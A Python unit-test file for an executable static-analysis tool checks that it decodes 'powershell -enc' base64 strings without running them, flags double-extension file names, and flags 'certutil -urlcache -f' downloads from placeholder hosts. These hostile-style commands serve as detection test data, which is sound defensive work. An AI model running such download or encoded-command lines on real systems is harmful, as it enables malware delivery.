import base64
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from decompai.pipeline import analyze
from decompai.static_analysis.pe import MAX_ANALYSIS_STRING_BYTES, MAX_STRING_BYTES, MAX_STRINGS
from decompai.static_analysis.context_checks import inspect

class ContextTests(unittest.TestCase):
    def report(self, text='', name='file.exe'):
        return dict(filename=name, stages={}, findings=[], evidence=[], properties={'strings':[
            dict(text=text, offset=32, encoding='ASCII')]})

    def test_encoded_command_is_decoded_without_execution(self):
        command='Write-Output "hello"'
        encoded=base64.b64encode(command.encode('utf-16le')).decode()
        report=self.report('powershell -enc '+encoded)
        inspect(report)
        self.assertEqual(report['decoded_commands'][0]['text'],command)
        self.assertFalse(report['decoded_commands'][0]['executed'])
        self.assertEqual(len(report['findings']),1)

    def test_utf16_evidence_coordinates_and_jsonb_safe_decoded_text(self):
        payload = base64.b64encode(('Write-Output "ok"' + chr(0)).encode('utf-16le')).decode()
        report = self.report('prefix powershell -enc ' + payload)
        report['properties']['strings'][0]['encoding'] = 'UTF-16LE'
        inspect(report)
        decoded, = report['decoded_commands']
        self.assertEqual(decoded['source_offset'], 32 + 2 * len('prefix '))
        self.assertNotIn(chr(0), decoded['text'])
        self.assertEqual(report['evidence'][0]['offset'], decoded['source_offset'])

    def test_unread_file_has_no_filename_findings(self):
        report = self.report(name='file.pdf.exe')
        report['input_status'] = 'unread'
        inspect(report)
        self.assertEqual(report['stages']['context'], 'skipped')
        self.assertFalse(report['findings'])

    def test_truncated_base64_prefix_is_not_exported_as_complete_command(self):
        payload = base64.b64encode('Write-Output "ok!"'.encode('utf-16le')).decode()
        report = self.report('powershell -enc ' + payload)
        row = report['properties']['strings'][0]
        row['length'] = len(row['text']) + 4
        inspect(report)
        self.assertEqual(len(report['findings']), 1)
        self.assertNotIn('decoded_commands', report)

    def test_names_and_command_context(self):
        report=self.report(name='invoice.pdf.exe'); inspect(report)
        self.assertEqual(len(report['findings']),1)
        report=self.report('someprogram -enc AAAAAAAAAAAAAAAAAAAA'); inspect(report)
        self.assertFalse(report['findings'])
        report=self.report('certutil -urlcache -f https://example.invalid/a'); inspect(report)
        self.assertEqual(len(report['findings']),1)


class StringPipelineTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        env = patch.dict(os.environ, DECOMPAI_DB_CONFIG='')
        env.start()
        self.addCleanup(env.stop)
        self.sample = (Path(__file__).resolve().parents[1] / 'examples' / 'empty.exe').read_bytes()

    def scan(self, tail):
        path = self.root / 'control.exe'
        path.write_bytes(self.sample + b'\0' + tail)
        return analyze(path, self.root / 'out', static_only=True)[0]

    def test_commands_and_indicators_beyond_preview_keep_exact_offsets(self):
        command = 'Write-Output "hello"'
        encoded = base64.b64encode(command.encode('utf-16le')).decode()
        prefix = 'A' * 300 + ' '
        url = 'https://long-string.example.test/check'
        text = prefix + 'powershell -enc ' + encoded + ' ' + url
        for encoding, scale in (('ascii', 1), ('utf-16le', 2)):
            with self.subTest(encoding=encoding):
                report = self.scan(text.encode(encoding))
                findings = [f for f in report['findings'] if f['rule'] == 'CONTEXT_ENCODED_COMMAND']
                self.assertEqual(len(findings), 1)
                evidence = next(e for e in report['evidence'] if e['id'] == findings[0]['evidence_ids'][0])
                self.assertEqual(evidence['offset'], len(self.sample) + 1 + len(prefix) * scale)
                self.assertEqual(report['decoded_commands'][0]['text'], command)
                self.assertEqual(report['heuristic']['score'], 35)
                self.assertEqual(report['stages']['context'], 'completed')
                self.assertEqual(report['stages']['strings'], 'completed')
                indicator = next(i for i in report['properties']['indicators'] if i['value'] == url)
                self.assertEqual(indicator['offset'], len(self.sample) + 1 + text.index(url) * scale)
                row = next(s for s in report['properties']['strings'] if s['offset'] == len(self.sample) + 1)
                self.assertLessEqual(len(row['text']) * scale, MAX_STRING_BYTES)
                self.assertTrue(row['truncated'])
                self.assertNotIn(encoded, row['text'])
                self.assertEqual(report['properties']['strings'], report['pe']['strings'])

    def test_analysis_length_and_string_count_limits_mark_partial(self):
        tails = [b'A' * (MAX_ANALYSIS_STRING_BYTES + 1)]
        for tail in tails:
            with self.subTest(size=len(tail)):
                report = self.scan(tail)
                self.assertEqual(report['stages']['strings'], 'partial')
                self.assertEqual(report['stages']['context'], 'partial')
                self.assertEqual(report['stages']['static'], 'partial')
                self.assertEqual(report['verdict'], 'недостаточно данных')
                self.assertTrue(report['limits'])
                self.assertTrue(any('не проверена' in note for note in report['context_notes']))

    def test_display_limit_does_not_hide_late_content(self):
        tail = b'benign-string\0' * 1000 + b'certutil -urlcache -f https://late.example.test/file\0'
        report = self.scan(tail)
        self.assertEqual(report['stages']['strings'], 'completed')
        self.assertTrue(any(f['rule'] == 'CONTEXT_SYSTEM_TOOL' for f in report['findings']))
        self.assertLessEqual(len(report['properties']['strings']), MAX_STRINGS)
        self.assertGreater(report['properties']['string_count'], 1000)
        self.assertTrue(any(i['value'] == 'https://late.example.test/file' for i in report['properties']['indicators']))
